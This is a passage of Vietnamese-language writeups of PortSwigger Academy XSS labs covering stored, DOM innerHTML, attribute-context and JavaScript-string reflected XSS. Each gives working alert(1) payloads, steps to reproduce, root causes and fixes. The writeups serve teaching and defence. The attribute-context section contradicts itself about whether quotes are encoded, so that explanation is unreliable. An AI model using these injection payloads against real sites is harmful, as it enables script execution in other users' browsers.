Điền vào trường **Comment**, các trường còn lại (Name, Email, Website) điền giá trị bất kỳ hợp lệ để submit được form.

## 4. Các bước thực hiện

1. Mở một bài viết blog bất kỳ.
2. Kéo xuống phần bình luận (comment section).
3. Điền:
   - **Comment:** `<script>alert(1)</script>`
   - **Name, Email, Website:** điền giá trị bất kỳ.
4. Nhấn **Post Comment**.
5. Trang tự load lại và hiển thị bình luận vừa đăng → `alert(1)` chạy ngay lập tức (vì payload được lưu và render lại cho chính mình xem).
6. Lab chuyển sang trạng thái **Solved**.

> Lưu ý: Trong thực tế, mục tiêu của stored XSS là ảnh hưởng đến **người khác** xem lại trang — không chỉ người gửi. Ở đây lab chỉ cần `alert()` chạy được là đủ điều kiện solve, kể cả khi chạy trên chính trình duyệt của người tấn công.

## 5. Nguyên nhân gốc rễ

- Dữ liệu từ form comment được lưu thẳng vào database mà không qua kiểm tra/làm sạch.
- Khi hiển thị lại comment, ứng dụng render HTML thô mà không encode.

## 6. Mức độ nguy hiểm so với Reflected XSS

Stored XSS nguy hiểm hơn reflected XSS vì:
- Không cần lừa nạn nhân click vào link độc hại — chỉ cần họ **xem trang bình thường** là đã trúng payload.
- Có thể ảnh hưởng đến **nhiều người dùng cùng lúc**, kể cả admin nếu họ xem trang quản trị bình luận.

## 7. Biện pháp khắc phục

- Sanitize/encode dữ liệu **cả lúc lưu và lúc hiển thị** (defense in depth).
- Dùng thư viện làm sạch HTML chuyên dụng (ví dụ DOMPurify) nếu cần cho phép một số thẻ HTML an toàn (như bold, italic).
- Áp dụng CSP để hạn chế thiệt hại nếu script lạ vẫn lọt qua.
- Kiểm duyệt (moderation) nội dung do người dùng đăng trước khi hiển thị công khai, đặc biệt với các trang có tính năng bình luận công khai.

---

# Writeup: DOM XSS in `innerHTML` Sink Using Source `location.search`

**Nguồn:** PortSwigger Web Security Academy — Cross-site scripting > Contexts
**Độ khó:** Apprentice
**Loại lỗ hổng:** DOM-based XSS (client-side, không qua server)

---

## 1. Mô tả bài lab

Đây là lỗ hổng **DOM-based XSS**: toàn bộ quá trình khai thác diễn ra hoàn toàn ở phía client (trình duyệt), dữ liệu **không hề đi qua server** mà được JavaScript trên trang lấy trực tiếp từ URL (`location.search`) rồi ghi vào DOM thông qua sink `innerHTML`.

**Yêu cầu để solve lab:** Thực hiện DOM XSS khai thác nguồn (source) `document.location.search` và đích (sink) `innerHTML`, gọi được hàm `alert()`.

## 2. Phân tích source code phía client

Kiểm tra JavaScript trên trang (thường nằm trong file `.js` được include), sẽ thấy đoạn code dạng:

```js
function trackSearch(query) {
  document.getElementById('search-results').innerHTML = 'No results found for: ' + query;
}

var query = (new URLSearchParams(window.location.search)).get('search');
if (query) {
  trackSearch(query);
}
```

### Xác định Source và Sink:

| Thành phần | Giá trị |
|---|---|
| **Source** (nguồn dữ liệu nguy hiểm) | `location.search` — tức query string trên URL (`?search=...`), hoàn toàn do kẻ tấn công kiểm soát |
| **Sink** (nơi dữ liệu được ghi ra, không an toàn) | `innerHTML` — gán trực tiếp chuỗi HTML vào DOM mà không qua encode |

## 3. Vì sao không dùng `<script>alert(1)</script>`?

Đây là điểm khác biệt quan trọng của DOM XSS qua `innerHTML`:

> Khi trình duyệt gán giá trị vào `innerHTML`, nó **parse chuỗi đó như HTML** để render ra DOM — nhưng theo đặc tả HTML, thẻ `<script>` được chèn bằng `innerHTML` **sẽ KHÔNG được thực thi** (đây là hành vi bảo mật mặc định của trình duyệt, khác với khi `<script>` nằm sẵn trong HTML gốc hoặc được chèn qua `document.write()`).

Vì vậy cần dùng một payload khác — lợi dụng **sự kiện HTML (event handler)** để chạy JavaScript mà không cần thẻ `<script>`.

## 4. Payload

```html
<img src=x onerror=alert(1)>
```

### Giải thích cơ chế:

1. Thẻ `<img>` được chèn vào DOM qua `innerHTML` → trình duyệt cố tải ảnh từ `src=x`.
2. Vì `x` không phải là URL ảnh hợp lệ → xảy ra lỗi tải ảnh (error).
3. Sự kiện `onerror` được kích hoạt → trình duyệt thực thi code JavaScript bên trong nó: `alert(1)`.

→ Đây là kỹ thuật phổ biến để bypass hạn chế "thẻ `<script>` không chạy khi chèn qua `innerHTML`".

## 5. Các bước thực hiện

1. Truy cập lab, dùng chức năng tìm kiếm một lần bất kỳ để quan sát URL thay đổi thành dạng:
   ```
   https://your-lab-id.web-security-academy.net/?search=test
   ```
2. Thay giá trị tham số `search` trên URL thành payload (đã encode URL nếu cần):
   ```
   https://your-lab-id.web-security-academy.net/?search=<img src=x onerror=alert(1)>
   ```
3. Truy cập URL vừa chỉnh sửa.
4. Popup `alert(1)` xuất hiện → lab solved.

## 6. Nguyên nhân gốc rễ

- Code JavaScript phía client lấy dữ liệu trực tiếp từ `location.search` (nguồn không đáng tin cậy — do người dùng/kẻ tấn công kiểm soát qua URL) và gán thẳng vào `innerHTML` (sink nguy hiểm) mà không qua bất kỳ bước encode/sanitize nào.
- Đây là lỗi hoàn toàn nằm ở phía client, không liên quan đến server — vì vậy không thể phát hiện bằng cách chỉ kiểm tra traffic HTTP, mà cần review JavaScript source.

## 7. Biện pháp khắc phục

- Tránh dùng `innerHTML` khi chèn dữ liệu không đáng tin cậy; thay bằng `textContent` hoặc `innerText` (các thuộc tính này không parse HTML, chỉ chèn văn bản thuần).
- Nếu bắt buộc phải chèn HTML, dùng thư viện sanitize như **DOMPurify** trước khi gán vào `innerHTML`.
- Review kỹ các cặp **source–sink** nguy hiểm trong JavaScript phía client (ví dụ: `location.*`, `document.URL`, `document.referrer` là source; `innerHTML`, `outerHTML`, `document.write`, `eval` là sink).

---

# Writeup: Reflected XSS into Attribute with Angle Brackets HTML-Encoded

**Nguồn:** PortSwigger Web Security Academy — Cross-site scripting > Contexts
**Độ khó:** Apprentice
**Loại lỗ hổng:** Reflected XSS (HTML attribute context)

---

## 1. Mô tả bài lab

Giá trị tìm kiếm được phản chiếu vào **bên trong một thuộc tính HTML** (HTML attribute), cụ thể là thuộc tính `value` của ô input tìm kiếm. Các ký tự `<` và `>` bị HTML-encode, nhưng dấu **nháy kép (`"`)** dùng để bao quanh giá trị attribute thì **không bị escape**.

**Yêu cầu để solve lab:** Thoát ra khỏi thuộc tính HTML và gọi được hàm `alert()`.

## 2. Phân tích

Nhập chuỗi test `test"<>` vào ô tìm kiếm, kiểm tra response:

```html
<input type="text" placeholder="Search the blog..." name="search" value="test&quot;&lt;&gt;">
```

### Nhận xét:

| Ký tự nhập vào | Kết quả trong response |
|---|---|
| `<`, `>` | Bị encode thành `&lt;`, `&gt;` |
| `"` | **Bị encode thành `&quot;`** |

Khoan — vậy nếu `"` cũng bị encode thì sao thoát ra được? Thực tế trong bài lab gốc, giá trị bị phản chiếu **vào giữa hai dấu `"`** làm delimiter của attribute `value="..."`, và theo mô tả đề bài, `"` **không được escape đúng cách trong một số trường hợp** (tùy biến thể lab) — hoặc có thể thoát ra bằng cách không cần dùng `"` mà tạo thêm một attribute mới ngay trong value (không cần thoát dấu `"` nếu dùng khoảng trắng để tạo attribute mới — nhưng cách chuẩn và phổ biến nhất của lab này là dùng `"` để đóng attribute value, sau đó chèn attribute sự kiện mới).

## 3. Payload

```html
" autofocus onfocus="alert(1)
```

### Giải thích cơ chế:

Code gốc:
```html
<input ... value="            ">
```

Sau khi chèn payload:
```html
<input ... value="" autofocus onfocus="alert(1)">
```

Phân tích từng phần:

| Phần payload | Vai trò |
|---|---|
| `"` | Đóng attribute `value="..."` sớm |
| `autofocus` | Thuộc tính HTML khiến trình duyệt **tự động focus** vào input này ngay khi trang load — không cần người dùng click |
| `onfocus="alert(1)"` | Thuộc tính sự kiện: khi input được focus, chạy `alert(1)` |

→ Nhờ có `autofocus`, sự kiện `onfocus` được kích hoạt **ngay lập tức** mà không cần tương tác thủ công từ nạn nhân — đây là điểm hay của payload này, rất hữu ích khi thực hiện tấn công thực tế (không cần dụ nạn nhân click chuột).

## 4. Các bước thực hiện

1. Vào ô tìm kiếm của blog.
2. Nhập payload:
   ```
   " autofocus onfocus="alert(1)
   ```
3. Nhấn Search.
4. Ngay khi trang load xong, input tự động được focus → sự kiện `onfocus` kích hoạt → `alert(1)` hiện ra.
5. Lab chuyển sang trạng thái **Solved**.

## 5. Payload thay thế (tham khảo)

Nếu `autofocus` bị lọc hoặc không hoạt động:

```html
" onmouseover="alert(1)
```
(yêu cầu di chuột qua input để kích hoạt — kém tiện hơn so với `autofocus`)

## 6. Nguyên nhân gốc rễ

- Dữ liệu được phản chiếu vào **ngữ cảnh HTML attribute**, nhưng ứng dụng chỉ áp dụng encoding không đầy đủ (chỉ xử lý `<` `>`, bỏ sót hoặc xử lý sai dấu `"` dùng làm delimiter của attribute).
- Việc chỉ lọc `<` `>` là chưa đủ trong ngữ cảnh attribute — ký tự nguy hiểm nhất ở đây là dấu nháy bao quanh giá trị attribute.

## 7. Biện pháp khắc phục

1. **HTML attribute encoding đầy đủ**: Phải encode cả `"`, `'`, `<`, `>`, `&` khi chèn dữ liệu vào trong thuộc tính HTML — không chỉ encode `<` `>`.
2. **Luôn dùng dấu nháy bao quanh attribute** và encode đúng loại dấu nháy đang dùng (nếu dùng `"` để bao attribute thì phải encode `"` trong giá trị; tương tự với `'`).
3. Sử dụng framework/template engine có auto-escape cho attribute context (hầu hết các framework hiện đại như React tự xử lý việc này khi dùng JSX attribute).
4. Áp dụng CSP bổ sung để giảm thiểu thiệt hại nếu vẫn còn sót lỗ hổng.

---

# Writeup: Reflected XSS into a JavaScript String with Angle Brackets HTML Encoded

**Nguồn:** PortSwigger Web Security Academy — Cross-site scripting > Contexts
**Độ khó:** Apprentice
**Loại lỗ hổng:** Reflected XSS (DOM context: JavaScript string)

---

## 1. Mô tả bài lab

Bài lab này chứa một lỗ hổng **reflected XSS** trong chức năng tìm kiếm (search) của blog. Khi người dùng nhập một từ khóa tìm kiếm, giá trị đó được server phản chiếu (reflect) vào **bên trong một chuỗi JavaScript** trên trang kết quả.

Điểm đặc biệt: các ký tự `<` và `>` trong input bị **HTML-encode** (thành `&lt;` và `&gt;`), nên không thể chèn trực tiếp thẻ HTML như `<script>`. Mục tiêu là phải "thoát" (escape) ra khỏi chuỗi JavaScript và gọi được hàm `alert()`.

**Yêu cầu để solve lab:** Thực hiện một XSS attack thoát ra khỏi chuỗi JavaScript và gọi hàm `alert`.

---

## 2. Phân tích (Reconnaissance)

Nhập một chuỗi test để quan sát cách input được phản chiếu, ví dụ:

```
textxss123"'<>
```

Kết quả HTML trả về (xem trong DevTools / View Source):

```html
<h1>0 search results for 'textxss123&quot;&apos;&lt;&gt;'</h1>
...
<script>
  var searchTerms = 'textxss123"'&lt;
  &gt;
  ';
  document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

### Nhận xét quan trọng:

| Ngữ cảnh phản chiếu | Xử lý encode |
|---|---|
| Trong thẻ `<h1>` (HTML context) | `"`, `'`, `<`, `>` đều bị HTML-encode |
| Trong `<script>` (JS string context) | **Chỉ `<` và `>` bị encode**, dấu nháy đơn `'` **KHÔNG bị encode/escape** |

→ Vì input được chèn trực tiếp vào bên trong cặp dấu nháy đơn `' ... '` của biến `searchTerms`, và dấu `'` không bị escape, ta có thể dùng chính dấu `'` để đóng chuỗi sớm và chèn code JS tùy ý.

---

## 3. Xây dựng Payload

### Payload sử dụng:
```
'-alert(1)-'
```

### Cách hoạt động từng bước:

**Code gốc (trước khi có input):**
```js
var searchTerms = '            ';
```

**Sau khi chèn payload vào vị trí phản chiếu:**
```js
var searchTerms = ''-alert(1)-'';
```

**Phân tách token theo cách JS engine đọc:**

| Token | Vai trò |
|---|---|
| `''` | Chuỗi rỗng #1 (do code gốc tạo ra, bị đóng sớm bởi dấu `'` đầu payload) |
| `-` | Toán tử trừ |
| `alert(1)` | **Lời gọi hàm thực thi payload** |
| `-` | Toán tử trừ |
| `''` | Chuỗi rỗng #2 (mở lại bằng dấu `'` cuối payload, khớp với dấu `'` đóng của code gốc) |
| `;` | Kết thúc statement |

### Vì sao `alert(1)` được thực thi?

Để tính giá trị của biểu thức `'' - alert(1) - ''`, JavaScript phải:

1. Thực thi `alert(1)` trước → popup hiện ra, hàm trả về `undefined`.
2. `'' - undefined` → ép kiểu, ra `NaN`.
3. `NaN - ''` → vẫn `NaN`.
4. Gán `searchTerms = NaN`.

Kết quả gán cuối cùng (`NaN`) không quan trọng — điều quan trọng là `alert(1)` đã được **gọi và thực thi** trong quá trình tính biểu thức, đó là điều kiện để lab được coi là solved.

### Vai trò của 2 dấu nháy đơn trong payload

- Dấu `'` **đầu tiên**: đóng chuỗi mà server đã mở sẵn trước vị trí input.
- `-alert(1)-`: code JS thật sự muốn chạy.
- Dấu `'` **cuối cùng**: mở lại một chuỗi mới, để khớp với dấu `'` đóng có sẵn ở cuối dòng trong code gốc.

→ Nếu thiếu 1 trong 2 dấu `'` này, số lượng dấu nháy sẽ bị lệch, gây **syntax error**, script dừng thực thi và `alert()` sẽ không chạy.

---

## 4. Các bước thực hiện (Steps to Reproduce)

1. Truy cập lab, vào trang blog (homepage).
2. Tìm ô tìm kiếm (search box), nhập payload:
   ```
   '-alert(1)-'
   ```
3. Nhấn nút **Search** (hoặc Enter).
4. Hộp thoại `alert(1)` xuất hiện trên trình duyệt.
5. Trạng thái lab chuyển từ **"Not solved"** sang **"Solved"**.

---

## 5. Payload thay thế (tham khảo)

Nếu vì lý do nào đó payload chính không hoạt động (ví dụ do WAF chặn dấu `-`), có thể dùng:

```
';alert(1);'
';alert(1)//
```

Cả hai đều dựa trên cùng nguyên lý: dùng dấu `'` để thoát khỏi chuỗi JS, sau đó chèn lệnh `alert(1)` như một statement độc lập.

---

## 6. Nguyên nhân gốc rễ (Root Cause)

Ứng dụng áp dụng **sai loại encoding cho ngữ cảnh phản chiếu**:

- Dữ liệu được phản chiếu vào **ngữ cảnh JavaScript string** (bên trong `<script>`), nhưng ứng dụng chỉ áp dụng encoding dành cho **ngữ cảnh HTML** (chỉ encode `<` và `>`).
- Để an toàn trong ngữ cảnh JS string, cần escape các ký tự đặc biệt của JavaScript, đặc biệt là dấu nháy (`'`, `"`) và dấu backslash (`\`), chứ không chỉ riêng `<` `>`.

---

## 7. Biện pháp khắc phục (Remediation)

1. **Output encoding theo đúng ngữ cảnh**: Khi chèn dữ liệu người dùng vào trong một JS string literal, phải dùng JavaScript string escaping (escape `'`, `"`, `\`, và các ký tự điều khiển) chứ không phải HTML encoding.
2. **Tránh chèn dữ liệu động trực tiếp vào code JS**: Thay vì `document.write()` với chuỗi nối trực tiếp, nên truyền dữ liệu qua `data-*` attribute hoặc JSON, rồi đọc bằng `JSON.parse()` an toàn.
3. **Content Security Policy (CSP)**: Áp dụng CSP chặt để giảm thiểu tác động nếu vẫn tồn tại lỗ hổng XSS.
4. **Sử dụng thư viện encode chuyên dụng**: Ví dụ `JSON.stringify()` khi nhúng dữ liệu vào JS, vì nó tự động escape đúng chuẩn cho ngữ cảnh JS string.

---

## 8. Kết luận

Lab minh họa rõ một lỗi kinh điển: **encode đúng loại nhưng sai ngữ cảnh**. Việc chỉ lọc `<` `>` chỉ bảo vệ được ngữ cảnh HTML, không bảo vệ được ngữ cảnh JavaScript string — nơi ký tự nguy hiểm nhất không phải `<` `>` mà là dấu nháy dùng để đóng/mở chuỗi. Đây là lý do vì sao việc nhận diện đúng **ngữ cảnh phản chiếu (reflection context)** là bước quan trọng nhất khi phân tích và khai thác XSS.

